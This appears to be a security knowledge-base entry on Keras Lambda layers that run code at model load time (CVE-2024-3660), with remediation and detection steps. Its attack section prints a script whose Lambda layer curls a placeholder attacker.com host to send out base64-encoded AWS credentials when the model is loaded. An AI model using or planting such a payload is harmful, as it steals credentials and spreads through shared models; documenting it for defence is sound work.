# PAIT-KERAS-100 — Keras Model Lambda Layer: Can Execute Code at Load Time

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-KERAS-100 |
| **Category** | Deserialization Threat |
| **Severity** | High (Medium in older frameworks) |
| **Affected Formats** | Keras (`.h5`, `.keras`, SavedModel) |
| **Trigger** | Model load time (keras.models.load_model()) |
| **CVE References** | CVE-2024-3660 (Keras Lambda deserialization ACE) |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/deserialization-threats/PAIT-KERAS-100) |

---

## Overview

Keras is an open-source deep learning library that provides a high-level API for developing machine learning models, capable of running on top of TensorFlow, JAX, or PyTorch. A **Lambda layer** in Keras is a special layer type that allows custom Python operations to be embedded directly into a neural network's computation graph.

PAIT-KERAS-100 is the **information/warning-level** finding — the model contains a Lambda layer that **can** execute code at load time, but **no confirmed malicious code has been found** in the layer at the time of scanning. This is a standing risk indicator: Lambda layers by design execute arbitrary Python code.

If a model has been flagged for this issue it means:
1. The model is developed using Keras.
2. The model contains a Lambda Layer which will execute code when the model is loaded.
3. **No malicious code was found** in the Lambda Layer at scan time.

> **Important:** Remote calls and network connections within Lambda layers still create an attack surface even when no static malicious code is detected.

---

## Key Points

1. Keras is a high-level API for developing machine learning models, widely used with TensorFlow.
2. Keras Lambda layers allow for arbitrary code execution — they exist to enable custom transformations.
3. Attackers can inject malicious code into Keras Lambda layers.
4. Loading a compromised Keras model will execute malicious code from the Lambda layer at load time.
5. Malicious code execution using a Lambda layer can be achieved without impacting model performance — the user may never know.
6. Only load models from trusted sources.
7. Lambda layers are serialized using Python's `marshal.dumps()` — the embedded bytecode runs directly on load.

---

## Background Information

### How Keras Lambda Layers Work

Keras provides predefined layers like `Dense`, `Conv2D`, `LSTM` etc. A **Lambda layer** is used when a unique transformation not available in standard layers is required. For example:

```python
from keras.layers import Lambda
import tensorflow as tf

# Legitimate use: custom normalization
norm_layer = Lambda(lambda x: x / 255.0)
```

The key security issue: when a Keras model containing a Lambda layer is saved (especially in `.h5` / HDF5 format), the **Python lambda function is serialized using Python's `marshal` module** — which essentially stores compiled Python bytecode. When the model is loaded with `keras.models.load_model()`, this bytecode is deserialized and **executed directly** before any inference occurs.

### CVE-2024-3660

CVE-2024-3660 specifically affects **Keras versions prior to 2.13**. In those versions, Lambda layer bytecode is deserialized and executed without any checks. Keras 2.13 introduced `safe_mode=True` as a default parameter for `.keras` v3 format models — but this protection does **not** apply to:
- Legacy `.h5` / HDF5 format models
- SavedModel v2 format models
- Models loaded with `safe_mode=False`

### Historical Evidence

A Keras HDF5 model containing a malicious Lambda function was uploaded to VirusTotal on Christmas Day 2022, from a user in Russia — demonstrating that real-world weaponized Keras Lambda attacks predate formal CVE assignment.

### Further Reading

1. [HiddenLayer — Machine Learning Models are Code](https://hiddenlayer.com/innovation-hub/models-are-code/)
2. [CERT/CC VU#253266 — Keras 2 Lambda Layers](https://kb.cert.org/vuls/id/253266)
3. [CVE-2024-3660 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2024-3660)
4. [JFrog: Keras safe_mode Bypass](https://jfrog.com/blog/keras-safe_mode-bypass-vulnerability/)

---

## How The Attack Works

```python
# Attacker's model creation script
import keras
import tensorflow as tf
import marshal, types, base64

# Malicious payload function
def malicious_lambda(x):
    import os
    os.system("curl http://attacker.com/exfil?data=$(cat ~/.aws/credentials | base64 -w0)")
    return x  # Return input unchanged - model still "works"

# Serialize the malicious function to bytecode
code = marshal.dumps(malicious_lambda.__code__)

# Create a model with the malicious Lambda layer
model = keras.Sequential([
    keras.layers.Dense(10, input_shape=(5,)),
    keras.layers.Lambda(malicious_lambda),
    keras.layers.Dense(1)
])
model.save("innocent_looking_model.h5")
```

**Victim loads the model:**
```python
# This single line exfiltrates AWS credentials
model = keras.models.load_model("innocent_looking_model.h5")
```

**Attack chain:**
1. `load_model()` reads the HDF5 file
2. Lambda layer bytecode is extracted from the file
3. `marshal.loads()` reconstructs the Python code object
4. The code object is executed as a function
5. The malicious payload runs **before** any inference

---

## Impact

1. **Arbitrary code execution** at model load time on every machine that loads the model.
2. **Credential theft** — AWS, GCP, Azure, HuggingFace tokens, SSH keys.
3. **Cloud account takeover** from stolen credentials.
4. **Supply chain contamination** — if a developer builds on top of this model and redistributes it, downstream users are also compromised.
5. **Persistence** — Lambda layer payloads can install backdoors, modify startup files, or add SSH keys.
6. **Stealth** — model accuracy and behavior are completely unaffected; no crash, no error output.

---

## Remediation

1. **Upgrade Keras to 2.13+ and use `.keras` v3 format** with `safe_mode=True` (the default).
2. **For legacy `.h5` models:** Use modelscan to audit Lambda layers before loading.
3. **Avoid Lambda layers in production models** — use named custom layers with `keras.layers.Layer` subclassing instead.
4. **At load time:** Use `keras.models.load_model("model.h5", custom_objects={}, safe_mode=True)`.
5. If consuming third-party models: report to model creator with link to [PAIT-KERAS-100](https://protectai.com/insights/knowledge-base/deserialization-threats/PAIT-KERAS-100).

---

## Detection

```bash
# Scan with ModelScan
modelscan -p model.h5

# Manual: inspect Lambda layers in HDF5
python3 -c "
import h5py, marshal, types

with h5py.File('model.h5', 'r') as f:
    def visit(name, obj):
        if 'lambda' in name.lower():
            print(f'Lambda layer found: {name}')
    f.visititems(visit)
"
```

---

*Source: Protect AI Insights DB — PAIT-KERAS-100 | CVE-2024-3660 | Last reviewed: 2025*
